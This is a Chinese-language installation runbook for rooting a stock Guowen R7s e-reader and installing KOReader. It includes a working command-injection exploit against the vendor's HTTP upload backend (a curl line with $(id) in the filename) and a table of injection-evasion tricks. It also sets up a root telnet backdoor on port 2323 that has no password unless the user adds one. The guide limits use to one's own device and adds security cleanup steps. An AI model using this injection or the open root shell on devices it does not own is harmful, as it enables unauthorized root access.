# Runbook：从零开始 —— 原厂 R7s → 能用的 KOReader

> 面向**新用户**：你手里有一台原厂国文 R7s，想装 KOReader。
> 从「设备还什么都没动」走到「开机自动进 KOReader、开机自动联网」。
>
> 全程约 20–40 分钟，其中**必须人守着设备的两段**：
> ① 开机后 3 分钟内（在 Qtopia 里连 WiFi + 开「WiFi 传输」）；
> ② 装机完重启那一下。

## 0. 前提

| 准备 | 说明 |
|---|---|
| 一台国文 R7s（USB 型号 `epd78a`） | 4 GB 空间放 KOReader |
| 一台能跑 Python 3 的电脑 | 装机脚本跑在电脑上 |
| 电脑与设备**同一个 WiFi 网段** | 全程走 WiFi（**不依赖 USB**：这台机器的 USB 只编了 mass storage + MTP，给不了命令通道） |
| 大约半小时 | 其中大部分是等下载 |

## 1. 设备上：连 WiFi + 开「WiFi 传输」

**这是唯一一件必须人在设备上做的事。**

1. 长按电源键开机，等 Qtopia 起来。
2. 在 Qtopia 里连上你的 WiFi。
3. 打开**「WiFi 传输」**（有的固件叫「WiFi 传书」/「网络传输」）。
4. **屏幕上会直接显示设备的 IP 地址**（形如 `192.168.x.x`）—— 把它记下来。

> ⚠️ **原厂开机本来就不联网。** 厂商的引导脚本只有在 `mac.txt` 不存在时才碰
> WiFi，而这台机器上它存在 ⇒ 那个分支永远不跑 ⇒ 每次重启都要手动连一次。
> 这不是坏了，是原厂的设计。
>
> 装完之后这件事就不再需要人做了：网络守护会在每次开机时自己把链路拉起来。

## 2. 电脑上：确认三个端口在听

```bash
for p in 21 23 80; do nc -z -G 2 <设备IP> $p && echo "$p open" || echo "$p closed"; done
```

三个端口对应原厂固件里的三个服务：

| 端口 | 服务 | 用途 |
|---|---|---|
| 21 | `pure-ftpd` | 匿名 FTP，读回文件 |
| 23 | telnet | 原厂 telnetd（**口令未破，历史上走不通**） |
| 80 | nginx | 「WiFi 传输」的网页后端 |

## 3. 拿 root

厂商这个 HTTP 上传后端（`onupload.lua`）把**上传的文件名直接拼进一条双引号
shell 命令**，而 nginx 是以 root 跑的 ⇒ 文件名里的 `$(...)` 会被执行。

本仓把它包成了工具（两条通道、注入规则、结果回读都处理好了）：

```bash
python3 tools/r7s_shell.py --backend http --host <设备IP> --exec 'id'
```

期望输出：`uid=0(root) gid=0(root)`。

拿到 root 之后，telnet 2323 那条路**不需要**再走 —— 后面的装机脚本可以全程用
这条 HTTP 注入通道操作设备。

### 想看原理（一行 curl 的等价写法）

```bash
curl -F 'files[]=@/tmp/x;filename=x$(id).txt' http://<设备IP>/uploadfile
```

注入点是文件名里的 `$( )`；执行结果的 cwd 是 `/user/WiFi传书`，用 FTP
`RETR WiFi传书/` 读回。**注入约束**（工具已经处理，手写时要注意）：

| 约束 | 原因 |
|---|---|
| 文件名不能含 `/` | 先被 basename 处理 |
| 空白会被 `trim()` 删掉 | 用 `${IFS}` 代表空格 |
| 不能含 `&` | 多部分表单体里 `&` 会分裂字段 ⇒ 用 `;` |
| 不能含 `"` | `onupload.lua` 会把它换成 `'` |

> ⚠️ **这是厂商固件里的一个未修复漏洞。** 本仓只让你在**自己的设备**上用它。
> 装完之后请**在设备上关掉「WiFi 传输」**（详见 §6）。

## 4. 装 KOReader

```bash
# ① 打出带移植的包（下载官方 KOReader ≈ 41 MB，核对 sha256）
./build/r7s/make-dist.sh

# ② 装机（原厂设备：先走 HTTP 注入拿 root）
python3 tools/r7s_install.py --stock --host <设备IP>

# ③ 连带接管开机引导（**改完要重启才生效**）
python3 tools/r7s_install.py --stock --host <设备IP> --takeover
```

装机脚本按 `build/r7s/manifest.tsv` 逐项推文件，每一项都核对 md5；
任何一项失败会**自动回滚到该项之前的状态**并退出非零。

装的内容：

1. KOReader 官方 **kindle** 包 → `/user/koreader/`
   （⚠️ 必须是 kindle 包：设备是 armel **软浮点**，kobo 的 armhf 包「浮点全错且不崩」）；
2. 本仓的设备适配（显示 / 触摸 / 前光 / 电源 / 旋转）→ `apply.sh`（幂等，可重复跑）；
3. 网络守护 + 两个看门狗 → `/user/`；
4. 开机引导 wrapper → `/opt/script/startqpe`（**原厂脚本先备份成 `.bak`**）。

## 5. 重启 + 验收

**重启方式二选一**：

| 方式 | 怎么做 | 需要网络吗 |
|---|---|---|
| 软重启 | 设备 shell 里 `sync; /sbin/reboot` | 需要通道还活着 |
| 硬断电 | **长按电源键 ≥6 秒**（松手即取消）⇒ 再短按约 1 秒上电 | **不需要** |

⚠️ 硬断电的判据是 `pmu_powkey_off_time = 6000 ms`（**从按下算起**），
且 PMIC 执行的是**断电**不是 reset。屏幕出现「正在充电」界面就是断电成功。

重启后按顺序核对：

| # | 判据 | 怎么看 |
|---|---|---|
| 1 | telnet 2323 约 **20–30 秒**内可达 | `nc -z <设备IP> 2323` |
| 2 | 网络守护健康 | `cat /user/r7s_net.status` ⇒ `healthy carrier=1 ip=... supp=1 kills=0` |
| 3 | KOReader 起来了、原厂界面没抢屏 | `tail -3 /user/r7s_coldboot.log` ⇒ `qp=0 ko=1 own=koreader` |
| 4 | 启动日志第一行是日志自己的位置 | `head -1 /tmp/ko.out` ⇒ `KOReader: log -> /tmp/ko.out ...` |
| 5 | **屏幕方向对** | 屏上会有一张校准图：黑块在**左上角**、箭头**朝上**、边框完整 |
| 6 | **墨水屏波形可接受** | 人眼看残影/拖影/闪刷 |

第 5、6 条**必须人眼看** —— 缓冲真值看不出面板实际长什么样。

第 1 条不通 ⇒ **先在设备侧确认它开着**（`cat /proc/uptime` /
`netstat -ltn | grep 2323` / `tail /user/r7s_coldboot.log`），
**不要**先动网卡：守护脚本是自愈的。

## 6. 装完之后（安全收尾）

| 事项 | 怎么做 |
|---|---|
| **关掉「WiFi 传输」** | 在 Qtopia 里关掉它 —— 原厂的 FTP/HTTP **无认证**，同网段任何设备都能读写你的阅读器 |
| **给 2323 加口令** | `echo '你的口令' > /user/r7s_backdoor.pass; chmod 600 /user/r7s_backdoor.pass` |
| **或者干脆关掉 2323** | 在设备上创建 `/user/r7s_boot_telnet_off` ⇒ 开机链不再起这个端口 |
| 记住：**共享网络别开** | 咖啡厅 / 公司 / 酒店 / 共享热点 = 不要开着这个通道用这台设备 |

没建 `/user/r7s_backdoor.pass` = 2323 **没有口令**，等于一个 root shell。

## 7. 常见问题

| 症状 | 多半是 |
|---|---|
| `r7s_find.py` 说找不到设备 | 设备没连 WiFi，或没开「WiFi 传输」，或不在同一网段 |
| HTTP 注入没反应 | 「WiFi 传输」没开 / 固件已修 / 注入串里含空格、`&`、`"` |
| telnet 2323 连不上 | 守护没起来或正在自愈 ⇒ 看 `/user/r7s_net.status`；**别**手动 down 网卡 |
| 屏幕全黑/全白、方向反了 | 显示路径没合上 ⇒ 跑 `tools/r7s_verify.py geom` 看缓冲真值 |
| 墨水残影严重 | 波形被改成了 GC16/GL16 ⇒ 改回 `EINK_CLEAR_MODE`（`/user/r7s_wave_policy`） |
| 点击没反应但屏变了 | 输入独占（grab）开着 ⇒ `KO_DONT_GRAB_INPUT=true` 关闭 |
| 装完还是原厂界面 | `/user/r7s_last_reader` 里没有 `koreader` ⇒ 在开机选择器里选一次 KOReader |
| 装完重启后没网 | 看 `/user/r7s_boot.log`：guard 在不在、supplicant 起没起 |

## 8. 回滚

| 回什么 | 怎么回 |
|---|---|
| 开机引导 | `/opt/script/startqpe.bak`（原厂脚本，**字节覆盖**，不要 `rm`） |
| 网络守护 | `/user/r7s_net_guard.sh.bak` + `r7s_net_rollback.sh` |
| KOReader | 删掉 `/user/koreader` 即可，原厂界面不受影响 |

## 相关

- 用户向的完整说明（公开仓）：`build/r7s/public/INSTALL.md`
- 装机顺序与铁律：`build/r7s/README.md`
- 引导链规范：`docs/07-hardware/SPEC-boot-sequence.md`
- 设备事实：`docs/07-hardware/SPEC-device-facts.md`
